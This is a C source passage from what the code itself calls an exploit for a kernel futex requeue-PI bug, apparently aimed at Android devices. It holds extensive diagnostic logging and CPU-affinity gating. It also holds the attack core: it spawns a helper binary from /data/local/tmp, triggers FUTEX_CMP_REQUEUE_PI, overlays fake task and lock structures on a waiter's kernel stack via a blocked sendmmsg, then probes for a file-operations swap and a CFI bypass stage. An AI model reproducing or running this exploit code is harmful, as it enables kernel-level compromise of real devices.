  char owner_syscall[144];
  char owner_wchan[96];
  int waiter_syscall_errno =
      rmg_diag_pi_read_task_text(waiter, "syscall", waiter_syscall,
                                 sizeof(waiter_syscall));
  int waiter_wchan_errno =
      rmg_diag_pi_read_task_text(waiter, "wchan", waiter_wchan,
                                 sizeof(waiter_wchan));
  int owner_syscall_errno =
      rmg_diag_pi_read_task_text(owner, "syscall", owner_syscall,
                                 sizeof(owner_syscall));
  int owner_wchan_errno =
      rmg_diag_pi_read_task_text(owner, "wchan", owner_wchan,
                                 sizeof(owner_wchan));
  uint32_t source_word = __atomic_load_n(&f_wait, __ATOMIC_ACQUIRE);
  uint32_t target_word = __atomic_load_n(&f_pi_target, __ATOMIC_ACQUIRE);
  uint32_t chain_word = __atomic_load_n(&f_pi_chain, __ATOMIC_ACQUIRE);
  uint32_t sanitize_word = __atomic_load_n(&f_pi_sanitize, __ATOMIC_ACQUIRE);
  int waiter_is_waiting = atomic_load_explicit(&waiter_waiting,
                                                memory_order_acquire);
  int owner_is_started = atomic_load_explicit(&owner_started,
                                               memory_order_acquire);
  int owner_chain_done_value = atomic_load_explicit(&owner_chain_done,
                                                    memory_order_acquire);
  int cpu = sched_getcpu();

  pr_info("PI_CMP_CYCLE phase=%s cmp=%ld/%d self=%d cpu=%d waiter=%d "
          "owner=%d waiter_waiting=%d owner_started=%d owner_chain_done=%d "
          "f_wait=%08x f_pi_target=%08x f_pi_chain=%08x f_pi_sanitize=%08x "
          "waiter_syscall=%d:%s waiter_wchan=%d:%s "
          "owner_syscall=%d:%s owner_wchan=%d:%s\n",
          phase, cmp_ret, cmp_errno, self, cpu, waiter, owner,
          waiter_is_waiting, owner_is_started, owner_chain_done_value,
          source_word, target_word, chain_word, sanitize_word,
          waiter_syscall_errno, waiter_syscall, waiter_wchan_errno,
          waiter_wchan, owner_syscall_errno, owner_syscall,
          owner_wchan_errno, owner_wchan);

  /* util.c caps durable checkpoint text at 255 bytes. Keep the durable
   * record focused on the owner phase: owner_started/owner_chain_done mark
   * the owner's start/completion state, while os/ow preserve a syscall
   * prefix and the full rt_mutex_wait_proxy_lock WCHAN. Full waiter and owner
   * strings remain in the verbose log line above. */
  char detail[256];
  snprintf(detail, sizeof(detail),
           "ph=%.4s cmp=%ld/%d self=%d cpu=%d wait=%d start=%d done=%d "
           "fw=%08x target=%08x chain=%08x san=%08x "
           "os_e=%d:%.64s ow_e=%d:%.48s",
           phase, cmp_ret, cmp_errno, self, cpu, waiter_is_waiting,
           owner_is_started, owner_chain_done_value, source_word,
           target_word, chain_word, sanitize_word, owner_syscall_errno,
           owner_syscall, owner_wchan_errno, owner_wchan);
  rmg_diag_checkpoint_text_force("pi-cmp-cycle-state",
                                 (unsigned long long)(unsigned int)waiter,
                                 (unsigned long long)(unsigned int)owner,
                                 detail);
}
#endif

#if RMG_DIAG_PI_PRE_CMP_MASK_GATE
static int rmg_diag_pi_pre_cmp_affinity_gate(
    int waiter_cpu, int helper_cpu, int consumer_cpu,
    unsigned long long *allowed_bits_out) {
  cpu_set_t inherited, all_cpus, allowed, restored;
  CPU_ZERO(&inherited);
  memset(&all_cpus, 0xff, sizeof(all_cpus));
  CPU_ZERO(&allowed);
  CPU_ZERO(&restored);

  errno = 0;
  int inherited_ret = sched_getaffinity(0, sizeof(inherited), &inherited);
  int inherited_errno = inherited_ret == 0 ? 0 : errno;
  unsigned long long inherited_bits = inherited_ret == 0
      ? rmg_diag_strict_affinity_mask64(&inherited) : 0;

  int widen_ret = -1;
  int widen_errno = 0;
  int allowed_ret = -1;
  int allowed_errno = 0;
  unsigned long long allowed_bits = 0;
  int restore_ret = -1;
  int restore_errno = 0;
  int restored_ret = -1;
  int restored_errno = 0;
  unsigned long long restored_bits = 0;

  if (inherited_ret == 0) {
    errno = 0;
    widen_ret = sched_setaffinity(0, sizeof(all_cpus), &all_cpus);
    widen_errno = widen_ret == 0 ? 0 : errno;
    if (widen_ret == 0) {
      errno = 0;
      allowed_ret = sched_getaffinity(0, sizeof(allowed), &allowed);
      allowed_errno = allowed_ret == 0 ? 0 : errno;
      if (allowed_ret == 0)
        allowed_bits = rmg_diag_strict_affinity_mask64(&allowed);
    }

    /* Restore even when the widened-mask read fails. This only changes the
     * calling thread's affinity and never writes system CPU policy. */
    errno = 0;
    restore_ret = sched_setaffinity(0, sizeof(inherited), &inherited);
    restore_errno = restore_ret == 0 ? 0 : errno;
    if (restore_ret == 0) {
      errno = 0;
      restored_ret = sched_getaffinity(0, sizeof(restored), &restored);
      restored_errno = restored_ret == 0 ? 0 : errno;
      if (restored_ret == 0)
        restored_bits = rmg_diag_strict_affinity_mask64(&restored);
    }
  }

  int waiter_target_tid = atomic_load_explicit(&waiter_tid,
                                               memory_order_acquire);
  cpu_set_t waiter_allowed;
  CPU_ZERO(&waiter_allowed);
  int waiter_affinity_ret = -1;
  int waiter_affinity_errno = ESRCH;
  unsigned long long waiter_allowed_bits = 0;
  if (waiter_target_tid > 0) {
    errno = 0;
    waiter_affinity_ret = sched_getaffinity(waiter_target_tid,
                                             sizeof(waiter_allowed),
                                             &waiter_allowed);
    waiter_affinity_errno = waiter_affinity_ret == 0 ? 0 : errno;
    if (waiter_affinity_ret == 0)
      waiter_allowed_bits = rmg_diag_strict_affinity_mask64(&waiter_allowed);
  }
  pr_info("RMG_PI_PRE_CMP_WAITER_AFFINITY tid=%d getaffinity=%d errno=%d "
          "mask=%016llx route_waiter_cpu=%d\n",
          waiter_target_tid, waiter_affinity_ret, waiter_affinity_errno,
          waiter_allowed_bits, waiter_cpu);

  int consumer_target_tid = atomic_load_explicit(&route_consumer_tid,
                                                 memory_order_acquire);
  int consumer_requested = atomic_load_explicit(
      &route_consumer_requested_cpu, memory_order_acquire);
  int consumer_selected = atomic_load_explicit(
      &route_consumer_selected_cpu, memory_order_acquire);
  int consumer_current = atomic_load_explicit(
      &route_consumer_current_cpu, memory_order_acquire);
  int consumer_ready = atomic_load_explicit(&route_consumer_pin_ready,
                                            memory_order_acquire);
  int consumer_pin_errno = atomic_load_explicit(&route_consumer_pin_errno,
                                                memory_order_acquire);
  unsigned long long consumer_recorded_mask = atomic_load_explicit(
      &route_consumer_affinity_mask, memory_order_acquire);
  cpu_set_t consumer_allowed;
  CPU_ZERO(&consumer_allowed);
  int consumer_affinity_ret = -1;
  int consumer_affinity_errno = ESRCH;
  unsigned long long consumer_allowed_bits = 0;
  if (consumer_target_tid > 0) {
    errno = 0;
    consumer_affinity_ret = sched_getaffinity(consumer_target_tid,
                                               sizeof(consumer_allowed),
                                               &consumer_allowed);
    consumer_affinity_errno = consumer_affinity_ret == 0 ? 0 : errno;
    if (consumer_affinity_ret == 0)
      consumer_allowed_bits =
          rmg_diag_strict_affinity_mask64(&consumer_allowed);
  }
  int consumer_allowed_count = 0;
  if (consumer_affinity_ret == 0) {
    for (int cpu = 0; cpu < 64 && cpu < CPU_SETSIZE; cpu++)
      consumer_allowed_count += CPU_ISSET(cpu, &consumer_allowed) ? 1 : 0;
  }
  int consumer_affinity_pass = consumer_ready && consumer_pin_errno == 0 &&
      consumer_target_tid > 0 && consumer_requested >= 0 &&
      consumer_selected >= 0 && consumer_selected == consumer_cpu &&
      consumer_current == consumer_cpu && consumer_affinity_ret == 0 &&
      consumer_allowed_count == 1 &&
      consumer_allowed_bits == (1ULL << consumer_cpu) &&
      consumer_recorded_mask == consumer_allowed_bits;
#if RMG_DIAG_PI_DYNAMIC_ROUTE_ROLES
  int consumer_role_cpu = rmg_diag_pi_consumer_cpu();
  int consumer_requested_match = consumer_requested == consumer_role_cpu &&
                                 consumer_role_cpu == consumer_cpu;
  consumer_affinity_pass = consumer_affinity_pass &&
                           consumer_requested_match;
#else
  int consumer_role_cpu = -1;
  int consumer_requested_match = 1;
#endif
  pr_info("RMG_PI_PRE_CMP_CONSUMER_AFFINITY tid=%d ready=%d pin_errno=%d "
          "requested=%d selected=%d current_at_pin=%d "
          "getaffinity=%d errno=%d mask=%016llx recorded=%016llx "
          "single_cpu=%d role_cpu=%d requested_match=%d pass=%d\n",
          consumer_target_tid, consumer_ready, consumer_pin_errno,
          consumer_requested, consumer_selected, consumer_current,
          consumer_affinity_ret, consumer_affinity_errno,
          consumer_allowed_bits, consumer_recorded_mask,
          consumer_allowed_count == 1, consumer_role_cpu,
          consumer_requested_match, consumer_affinity_pass);

  int current_cpu = sched_getcpu();
  int observer_cpu = RMG_DIAG_COW_OBSERVER_CPU;
  int restored_matches = inherited_ret == 0 && restore_ret == 0 &&
      restored_ret == 0 && restored_bits == inherited_bits;
  int roles_valid = waiter_cpu >= 0 && waiter_cpu < 64 &&
                    helper_cpu >= 0 && helper_cpu < 64 &&
                    observer_cpu >= 0 && observer_cpu < 64 &&
                    observer_cpu < CPU_SETSIZE &&
                    waiter_cpu != helper_cpu &&
                    waiter_cpu != consumer_cpu &&
                    helper_cpu != consumer_cpu &&
                    waiter_cpu != observer_cpu &&
                    helper_cpu != observer_cpu &&
                    consumer_cpu != observer_cpu;
  unsigned long long required_roles = roles_valid
      ? (1ULL << waiter_cpu) | (1ULL << helper_cpu) |
            (1ULL << consumer_cpu) | (1ULL << observer_cpu)
      : 0;
  int roles_allowed = allowed_ret == 0 && roles_valid &&
      (allowed_bits & required_roles) == required_roles;
  int passed = inherited_ret == 0 && widen_ret == 0 && allowed_ret == 0 &&
      roles_allowed && restored_matches && consumer_affinity_pass;
  *allowed_bits_out = allowed_bits;
  pr_info("RMG_PI_PRE_CMP_AFFINITY inherited=%016llx/%d/%d "
          "widen=%d/%d allowed=%016llx/%d/%d restore=%d/%d "
          "restored=%016llx/%d/%d restored_match=%d current_cpu=%d "
          "waiter=%d helper=%d consumer=%d observer=%d "
          "required_roles=%016llx roles_allowed=%d "
          "consumer_affinity_pass=%d "
          "pass=%d\n",
          inherited_bits, inherited_ret, inherited_errno, widen_ret,
          widen_errno, allowed_bits, allowed_ret, allowed_errno, restore_ret,
          restore_errno, restored_bits, restored_ret, restored_errno,
          restored_matches, current_cpu, waiter_cpu, helper_cpu, consumer_cpu,
          observer_cpu, required_roles, roles_allowed, consumer_affinity_pass,
          passed);
  return passed;
}

static int rmg_diag_pi_pre_cmp_read_core_ctl(
    unsigned long long *online_mask_out,
    unsigned long long *isolated_mask_out) {
  static const char path[] =
      "/sys/devices/system/cpu/cpu0/core_ctl/global_state";
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0)
    return errno ? errno : EIO;

  char buf[4096];
  ssize_t len = read(fd, buf, sizeof(buf) - 1);
  int read_errno = len < 0 ? (errno ? errno : EIO) : 0;
  close(fd);
  if (read_errno != 0)
    return read_errno;
  if (len <= 0)
    return EPROTO;
  if ((size_t)len >= sizeof(buf) - 1)
    return EOVERFLOW;
  buf[len] = '\0';

  unsigned long long seen_cpu = 0;
  unsigned long long seen_online = 0;
  unsigned long long seen_isolated = 0;
  unsigned long long online_mask = 0;
  unsigned long long isolated_mask = 0;
  int current_cpu = -1;
  char *line = buf;
  while (line != NULL && *line != '\0') {
    char *next = strchr(line, '\n');
    if (next != NULL)
      *next++ = '\0';
    while (*line == ' ' || *line == '\t' || *line == '\r')
      line++;

    char extra = '\0';
    int parsed_cpu = -1;
    int parsed_value = -1;
    int parsed = 0;
    if (strncmp(line, "CPU:", 4) == 0) {
      parsed = sscanf(line, "CPU: %d %c", &parsed_cpu, &extra);
      if (parsed != 1 || parsed_cpu < 0 || parsed_cpu >= 8)
        return EPROTO;
      unsigned long long bit = 1ULL << parsed_cpu;
      if (seen_cpu & bit)
        return EPROTO;
      seen_cpu |= bit;
      current_cpu = parsed_cpu;
    } else if (strncmp(line, "Online:", 7) == 0) {
      parsed = sscanf(line, "Online: %d %c", &parsed_value, &extra);
      if (parsed != 1 || current_cpu < 0 ||
          (parsed_value != 0 && parsed_value != 1))
        return EPROTO;
      unsigned long long bit = 1ULL << current_cpu;
      if (seen_online & bit)
        return EPROTO;
      seen_online |= bit;
      if (parsed_value)
        online_mask |= bit;
    } else if (strncmp(line, "Isolated:", 9) == 0) {
      parsed = sscanf(line, "Isolated: %d %c", &parsed_value, &extra);
      if (parsed != 1 || current_cpu < 0 ||
          (parsed_value != 0 && parsed_value != 1))
        return EPROTO;
      unsigned long long bit = 1ULL << current_cpu;
      if (seen_isolated & bit)
        return EPROTO;
      seen_isolated |= bit;
      if (parsed_value)
        isolated_mask |= bit;
    }
    line = next;
  }

  if (seen_cpu != 0xffULL || seen_online != 0xffULL ||
      seen_isolated != 0xffULL)
    return EPROTO;
  *online_mask_out = online_mask;
  *isolated_mask_out = isolated_mask;
  return 0;
}

static int rmg_diag_pi_pre_cmp_mask_gate(void) {
  unsigned long long allowed_mask = 0;
  unsigned long long online_mask = 0;
  unsigned long long isolated_mask = 0;
  int waiter_cpu = atomic_load_explicit(&route_waiter_core,
                                        memory_order_acquire);
  int consumer_cpu = atomic_load_explicit(&route_consumer_selected_cpu,
                                          memory_order_acquire);
#if RMG_DIAG_PI_DYNAMIC_ROUTE_HELPER
  int helper_cpu = __atomic_load_n(
      &rmg_diag_pi_selected_passive_helper_cpu, __ATOMIC_ACQUIRE);
#else
  int helper_cpu = RMG_DIAG_PASSIVE_COW_HELPER_CORE;
#endif
  int affinity_pass = rmg_diag_pi_pre_cmp_affinity_gate(
      waiter_cpu, helper_cpu, consumer_cpu, &allowed_mask);
  int core_ctl_errno = rmg_diag_pi_pre_cmp_read_core_ctl(
      &online_mask, &isolated_mask);
  unsigned long long available_mask = online_mask & ~isolated_mask;
  int current_cpu = sched_getcpu();
#if RMG_DIAG_PI_DYNAMIC_ROUTE_WAITER
#if RMG_DIAG_PI_DYNAMIC_ROUTE_HELPER
  /* The selector may fall back to CORE when CORE-1 and CORE-2 are isolated.
   * The live core_ctl availability check below still has to admit both roles. */
  int role_match = (waiter_cpu == CORE - 1 || waiter_cpu == CORE - 2 ||
                    waiter_cpu == CORE) &&
                   helper_cpu >= 4 && helper_cpu <= 6 &&
                   consumer_cpu >= 0 && consumer_cpu < 64 &&
                   consumer_cpu < CPU_SETSIZE &&
                   waiter_cpu != helper_cpu &&
                   waiter_cpu != consumer_cpu &&
                   waiter_cpu != RMG_DIAG_COW_OBSERVER_CPU &&
                   helper_cpu != consumer_cpu &&
                   helper_cpu != RMG_DIAG_COW_OBSERVER_CPU &&
                   consumer_cpu != RMG_DIAG_COW_OBSERVER_CPU;
#if RMG_DIAG_PI_DYNAMIC_ROUTE_ROLES
  int observer_cpu = RMG_DIAG_COW_OBSERVER_CPU;
  role_match = role_match && observer_cpu >= 0 && observer_cpu < 64 &&
               observer_cpu < CPU_SETSIZE;
#endif
#else
  /* Dynamic waiter placement has the same CORE fallback in fixed-helper mode. */
  int role_match = (waiter_cpu == CORE - 1 || waiter_cpu == CORE - 2 ||
                    waiter_cpu == CORE) &&
                   helper_cpu == RMG_DIAG_PASSIVE_COW_HELPER_CORE &&
                   consumer_cpu >= 0 && consumer_cpu < 64 &&
                   consumer_cpu < CPU_SETSIZE &&
                   waiter_cpu != helper_cpu &&
                   waiter_cpu != consumer_cpu &&
                   helper_cpu != consumer_cpu;
#endif
  unsigned long long required_roles =
      role_match ? (1ULL << waiter_cpu) | (1ULL << helper_cpu) |
                       (1ULL << consumer_cpu)
                 : 0;
#if RMG_DIAG_PI_DYNAMIC_ROUTE_ROLES
  if (role_match)
    required_roles |= 1ULL << observer_cpu;
#endif
  int core_ctl_match = core_ctl_errno == 0 && role_match &&
      (available_mask & required_roles) == required_roles;
#else
  int role_match = waiter_cpu == 5 && helper_cpu == 6 &&
                   consumer_cpu >= 0 && consumer_cpu < 64 &&
                   consumer_cpu < CPU_SETSIZE &&
                   waiter_cpu != consumer_cpu && helper_cpu != consumer_cpu;
  unsigned long long required_roles = role_match
      ? (1ULL << waiter_cpu) | (1ULL << helper_cpu) |
            (1ULL << consumer_cpu)
      : 0;
  int core_ctl_match = core_ctl_errno == 0 && online_mask == 0xffULL &&
      isolated_mask == 0x90ULL && available_mask == 0x6fULL &&
      (available_mask & required_roles) == required_roles;
#endif
#if RMG_DIAG_PI_DYNAMIC_ROUTE_WAITER
  int affinity_mask_match = 1;
#else
  int affinity_mask_match = allowed_mask == 0x6fULL;
#endif
  int passed = affinity_pass && affinity_mask_match && role_match &&
               core_ctl_match;

  if (passed) {
    pr_info("RMG_PI_PRE_CMP_GATE decision=pass allowed=%016llx "
            "affinity_pass=%d affinity_mask_match=%d "
            "waiter_cpu=%d helper_cpu=%d consumer_cpu=%d "
            "current_cpu=%d core_ctl_errno=0 "
            "online=%016llx isolated=%016llx available=%016llx "
            "dynamic_roles=%d\n",
            allowed_mask, affinity_pass, affinity_mask_match, waiter_cpu,
            helper_cpu, consumer_cpu, current_cpu, online_mask, isolated_mask,
            available_mask, RMG_DIAG_PI_DYNAMIC_ROUTE_WAITER);
#if RMG_DIAG_PI_STOP_BEFORE_CMP
    char role_snapshot[224];
    snprintf(role_snapshot, sizeof(role_snapshot),
             "affinity=%d,online=%016llx,isolated=%016llx,available=%016llx,"
             "corectl_errno=%d,current_cpu=%d,consumer_cpu=%d",
             affinity_pass, online_mask, isolated_mask, available_mask,
             core_ctl_errno, current_cpu, consumer_cpu);
    rmg_diag_checkpoint_text("pi-pre-cmp-role-snapshot", waiter_cpu,
                             helper_cpu, role_snapshot);
#endif
  } else {
    pr_warning("RMG_PI_PRE_CMP_GATE decision=skip allowed=%016llx "
               "affinity_pass=%d affinity_mask_match=%d "
               "waiter_cpu=%d helper_cpu=%d consumer_cpu=%d "
               "role_match=%d current_cpu=%d core_ctl_errno=%d "
               "online=%016llx isolated=%016llx available=%016llx "
               "core_ctl_match=%d dynamic_roles=%d\n",
               allowed_mask, affinity_pass, affinity_mask_match, waiter_cpu,
               helper_cpu, consumer_cpu, role_match, current_cpu, core_ctl_errno,
               online_mask, isolated_mask, available_mask, core_ctl_match,
               RMG_DIAG_PI_DYNAMIC_ROUTE_WAITER);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    char reason[192];
    snprintf(reason, sizeof(reason),
             "affinity=%d,waiter=%d,helper=%d,consumer=%d,corectl_errno=%d,online=%llx,isolated=%llx,available=%llx",
             affinity_pass, waiter_cpu, helper_cpu, consumer_cpu, core_ctl_errno,
             online_mask, isolated_mask, available_mask);
    rmg_diag_checkpoint_text("pi-pre-cmp-mask-gate-stop", allowed_mask,
                             online_mask, reason);
#endif
  }
  return passed;
}

static void rmg_diag_pi_abort_waiter_before_cmp(void) {
  atomic_store_explicit(&route_pre_cmp_abort, 1, memory_order_release);
#if RMG_DIAG_PI_RELEASE_TARGET_ON_STOP
  atomic_store_explicit(&rmg_diag_pi_target_release_needed, 0,
                        memory_order_relaxed);
  atomic_store_explicit(&rmg_diag_pi_release_decision_ready, 1,
                        memory_order_release);
#endif
  atomic_store(&punch_consume_stop, 1);
  long wake_ret = -1;
  int wake_errno = 0;
  int wake_attempts = 0;
  for (int i = 0; i < 100 && !atomic_load(&route_done); i++) {
    errno = 0;
    wake_ret = futex_op(&f_wait, FUTEX_WAKE, 1, NULL, NULL, 0);
    wake_errno = wake_ret < 0 ? errno : 0;
    wake_attempts++;
    if (wake_ret > 0)
      break;
    usleep(1000);
  }
  pr_info("RMG_PI_PRE_CMP_ABORT waiter_wake_ret=%ld errno=%d attempts=%d "
          "waiter_returned=%d route_done=%d\n",
          wake_ret, wake_errno, wake_attempts,
          atomic_load(&waiter_futex_returned), atomic_load(&route_done));
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint_text("pi-pre-cmp-waiter-wake", wake_ret,
                           (unsigned long long)wake_errno,
                           "cmp_requeue_pi=skipped,readiness=skipped");
#endif
}
#endif

static int w32_setup_shm(void) {
  w32_shm_fd = (int)syscall(SYS_memfd_create, "w32shm", MFD_CLOEXEC);
  if (w32_shm_fd < 0) {
    pr_error("waiter32 memfd_create errno=%d\n", errno);
    return -1;
  }
  if (ftruncate(w32_shm_fd, W32_SHM_SIZE) < 0) {
    pr_error("waiter32 ftruncate errno=%d\n", errno);
    close(w32_shm_fd);
    w32_shm_fd = -1;
    return -1;
  }
  w32_shm = mmap(NULL, W32_SHM_SIZE, PROT_READ | PROT_WRITE, MAP_SHARED,
                 w32_shm_fd, 0);
  if (w32_shm == MAP_FAILED) {
    pr_error("waiter32 mmap errno=%d\n", errno);
    close(w32_shm_fd);
    w32_shm_fd = -1;
    return -1;
  }
  memset((void *)w32_shm, 0, W32_SHM_SIZE);

  w32_f_wait = (uint32_t *)(w32_shm + W32_SHM_F_WAIT);
  w32_f_pi_target = (uint32_t *)(w32_shm + W32_SHM_F_PI_TARGET);
  w32_f_pi_chain = (uint32_t *)(w32_shm + W32_SHM_F_PI_CHAIN);
  return 0;
}

static int w32_setup_blocking_socket(void) {
  if (socketpair(AF_UNIX, SOCK_STREAM, 0, w32_stream_pair) < 0) {
    pr_error("waiter32 socketpair errno=%d\n", errno);
    return -1;
  }

  int sndbuf = 1;
  setsockopt(w32_stream_pair[0], SOL_SOCKET, SO_SNDBUF, &sndbuf,
             sizeof(sndbuf));

  /* Fill the send buffer so the next sendmmsg blocks. */
  char fill[4096];
  memset(fill, 0x42, sizeof(fill));
  for (;;) {
    int flags = MSG_DONTWAIT | MSG_NOSIGNAL;
    ssize_t n = send(w32_stream_pair[0], fill, sizeof(fill), flags);
    if (n <= 0) break;
  }

  /* Set a send timeout so the waiter32 doesn't block forever if the
   * walk doesn't unblock it. */
  struct timeval tv = {.tv_sec = 10, .tv_usec = 0};
  setsockopt(w32_stream_pair[0], SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));

  /* The sender fd must survive fork+exec (no CLOEXEC). dup it to a high
   * number to avoid collisions with the exploit's fd management. */
  int sender_fd = fcntl(w32_stream_pair[0], F_DUPFD, 800);
  if (sender_fd < 0) {
    pr_error("waiter32 dupfd sender errno=%d\n", errno);
    return -1;
  }
  close(w32_stream_pair[0]);
  w32_stream_pair[0] = sender_fd;

  /* Clear CLOEXEC on the sender fd so the child inherits it */
  fcntl(sender_fd, F_SETFD, 0);

  return 0;
}

static int w32_spawn(void) {
  /* Write overlay parameters into shared memory */
  w32_w64(W32_SHM_FAKE_TASK, (uint64_t)fake_task);
  w32_w64(W32_SHM_FAKE_LOCK, (uint64_t)fake_lock);
  w32_w32(W32_SHM_PRIO, 1);
  w32_w32(W32_SHM_SOCK_FD, (uint32_t)w32_stream_pair[0]);
  w32_w32(W32_SHM_CORE, (uint32_t)CORE);
  w32_w32(W32_SHM_OWNER_STARTED, 0);
  w32_w32(W32_SHM_OWNER_CHAIN, 0);
  w32_w32(W32_SHM_STATE, 0);

  pid_t child = fork();
  if (child < 0) {
    pr_error("waiter32 fork errno=%d\n", errno);
    return -1;
  }

  if (child == 0) {
    /* Child: dup the shm fd to fd 3 (expected by waiter32) */
    if (w32_shm_fd != 3) {
      dup2(w32_shm_fd, 3);
      close(w32_shm_fd);
    }
    /* Clear CLOEXEC on fd 3 */
    fcntl(3, F_SETFD, 0);

    /* Close fds we don't need (stderr stays for diagnostics) */
    close(w32_stream_pair[1]);

    static const char w32_path[] = "/data/local/tmp/cve-2026-43499-waiter32";
    execl(w32_path, w32_path, (char *)NULL);
    _exit(127);
  }

  w32_pid = child;
  pr_info("waiter32 spawned pid=%d\n", child);
  return 0;
}

void run_waiter32_route(void) {
  reset_main_route_state();
  atomic_store(&route_in_handler, 0);
  atomic_store(&ghost_bug_armed, 0);
  atomic_store(&waiter_futex_returned, 0);

  if (w32_setup_shm() < 0) return;
  if (w32_setup_blocking_socket() < 0) return;

  pthread_t sanitize_holder;
  f_pi_sanitize = 0;
  atomic_store(&sanitize_ready, 0);
  SYSCHK(pthread_create(&sanitize_holder, NULL, sanitize_holder_thread, NULL));
#if RMG_DIAG_PI_CONTROLLER_TRACE
  long long sanitize_wait_start_us = rmg_diag_pi_lifecycle_now_us();
  long long sanitize_next_heartbeat_us = 0;
  unsigned long long sanitize_wait_iterations = 0;
  rmg_diag_pi_controller_checkpoint("phase-enter", "sanitize-ready", 0,
                                      sanitize_wait_start_us, 0, 0);
#endif
  while (!atomic_load(&sanitize_ready)) {
#if RMG_DIAG_PI_CONTROLLER_TRACE
    sanitize_wait_iterations++;
    rmg_diag_pi_controller_heartbeat_if_due(
        "sanitize-ready", sanitize_wait_iterations, sanitize_wait_start_us,
        &sanitize_next_heartbeat_us);
#endif
    usleep(1000);
  }
#if RMG_DIAG_PI_CONTROLLER_TRACE
  rmg_diag_pi_controller_checkpoint("phase-return", "sanitize-ready",
                                     sanitize_wait_iterations,
                                     sanitize_wait_start_us,
                                     atomic_load(&sanitize_ready), 0);
#endif

  if (w32_spawn() < 0) return;

  /* Wait for waiter32 to be ready (state==1, has locked f_pi_chain) */
  for (int i = 0; i < 5000; i++) {
    if (w32_r32(W32_SHM_STATE) >= 1) break;
    usleep(1000);
  }
  if (w32_r32(W32_SHM_STATE) < 1) {
    pr_error("waiter32 did not reach ready state=%u\n",
             w32_r32(W32_SHM_STATE));
    kill(w32_pid, SIGKILL);
    return;
  }
  pid_t wpid = (pid_t)w32_r32(W32_SHM_WAITER_PID);
  atomic_store(&waiter_tid, (int)wpid);
  atomic_store(&waiter_ready, 1);
  atomic_store(&route_waiter_core, (int)CORE);
  pr_info("waiter32 ready pid=%d\n", wpid);

  /* Start the owner thread (uses shared-memory futex words) */
  pthread_t owner;
  SYSCHK(pthread_create(&owner, NULL, owner_thread_w32, NULL));
  while (!atomic_load(&owner_started)) {
    usleep(1000);
  }

  /* Wait for waiter32 to enter FUTEX_WAIT_REQUEUE_PI (state==2) */
  for (int i = 0; i < 5000; i++) {
    if (w32_r32(W32_SHM_STATE) >= 2) break;
    usleep(1000);
  }
  if (w32_r32(W32_SHM_STATE) < 2) {
    pr_error("waiter32 did not reach waiting state=%u\n",
             w32_r32(W32_SHM_STATE));
    kill(w32_pid, SIGKILL);
    return;
  }
  atomic_store(&waiter_waiting, 1);
  pr_info("waiter32 in FUTEX_WAIT_REQUEUE_PI\n");

  usleep(100000);

  /* Fire the CVE: CMP_REQUEUE_PI */
  errno = 0;
  long requeue_ret = futex_op(w32_f_wait, FUTEX_CMP_REQUEUE_PI, 1,
                              (void *)1, w32_f_pi_target, 0);
  int requeue_errno = errno;
  pr_info("CMP_REQUEUE_PI ret=%ld errno=%d (EDEADLK=%d)\n",
          requeue_ret, requeue_errno, EDEADLK);

  /* Send SIGUSR1 to the waiter32 process. The handler runs the compat
   * socketcall(SENDMMSG) overlay on the waiter's kernel stack. */
  usleep(10000);
  kill(wpid, SIGUSR1);
  pr_info("SIGUSR1 -> waiter32 pid=%d\n", wpid);

  /* Wait for the overlay to be blocking (state==4) */
  for (int i = 0; i < 5000; i++) {
    if (w32_r32(W32_SHM_STATE) >= 4) break;
    usleep(1000);
  }
  pr_info("waiter32 state=%u after SIGUSR1\n", w32_r32(W32_SHM_STATE));

  /* Start the consumer thread to fire the PI chain walk. */
  pthread_t consumer;
  atomic_store(&consumer_calls, 0);
  atomic_store(&consumer_success, 0);
  atomic_store(&punch_consume_stop, 0);
  atomic_store(&consumer_nice_val, 0);
  SYSCHK(pthread_create(&consumer, NULL, consumer_thread, NULL));

  atomic_store(&main_route_delay_usec, 10000);
  atomic_store(&punch_consume_go, 1);

  /* Wait for the consumer to complete */
  for (int i = 0; i < 3000; i++) {
    if (atomic_load(&consumer_calls) > 0) break;
    usleep(1000);
  }
  usleep(200000);
  atomic_store(&punch_consume_stop, 1);

  int calls = atomic_load(&consumer_calls);
  int success = atomic_load(&consumer_success);
  pr_info("waiter32 route walk calls=%d success=%d walk_us=%d state=%u\n",
          calls, success, atomic_load(&consumer_walk_us),
          w32_r32(W32_SHM_STATE));

  /* Check for the FOPS swap */
  int route_signal = calls > 0 && success > 0;
  if (route_signal) {
    __atomic_store_n(&fops_backing_retention_required, 1, __ATOMIC_RELEASE);
    retain_route_backing_if_needed();
  }
  if (route_signal) {
    int probe_fd = open(ashmem_path, O_RDWR | O_CLOEXEC);
    if (probe_fd >= 0) {
      char probe_buf[8] = {0};
      errno = 0;
      ssize_t probe_rd = pread(probe_fd, probe_buf, sizeof(probe_buf), 0);
      pr_info("fops probe: pread ret=%zd errno=%d\n", probe_rd, errno);
      close(probe_fd);
    }

    if (skip_cfi_stage) {
      cfi_last_step = 0;
      pr_info("skip_cfi_stage: accepting route as verified\n");
    } else if (try_cfi_stage()) {
      cfi_last_step = 0;
    } else if (!cfi_last_step) {
      cfi_last_step = 32;
    }
  } else {
    cfi_last_step = 33;
    cfi_last_errno = 0;
  }
  pr_info("waiter32 route done calls=%d success=%d step=%d errno=%d\n",
          calls, success, cfi_last_step, cfi_last_errno);

  atomic_store(&route_done, 1);

  /* Drain the blocking socket receiver to unblock waiter32's sendmmsg */
  {
    char drain[4096];
    for (int i = 0; i < 32; i++) {
      ssize_t n = recv(w32_stream_pair[1], drain, sizeof(drain),
                       MSG_DONTWAIT);
      if (n <= 0) break;
    }
  }

  /* Wait for waiter32 to exit */
  int wstatus = 0;
  for (int i = 0; i < 300; i++) {
    pid_t r = waitpid(w32_pid, &wstatus, WNOHANG);
    if (r > 0) break;
    usleep(10000);
  }
  pr_info("waiter32 exited status=%d\n", WEXITSTATUS(wstatus));

  atomic_store(&sanitize_ready, 2);
  pthread_join(sanitize_holder, NULL);
}

#if RMG_DIAG_COW_REQUIRE_CPUS_67 || RMG_DIAG_COW_ROLE_AWARE_PREFLIGHT
static int rmg_diag_cow_affinity_preflight(void);
#endif

void run_main_route_threads(void) {
  /* run_exploit() resets route state before pre-CMP CPU role selection.
   * Keep that reset ahead of the selector so this function cannot erase roles. */
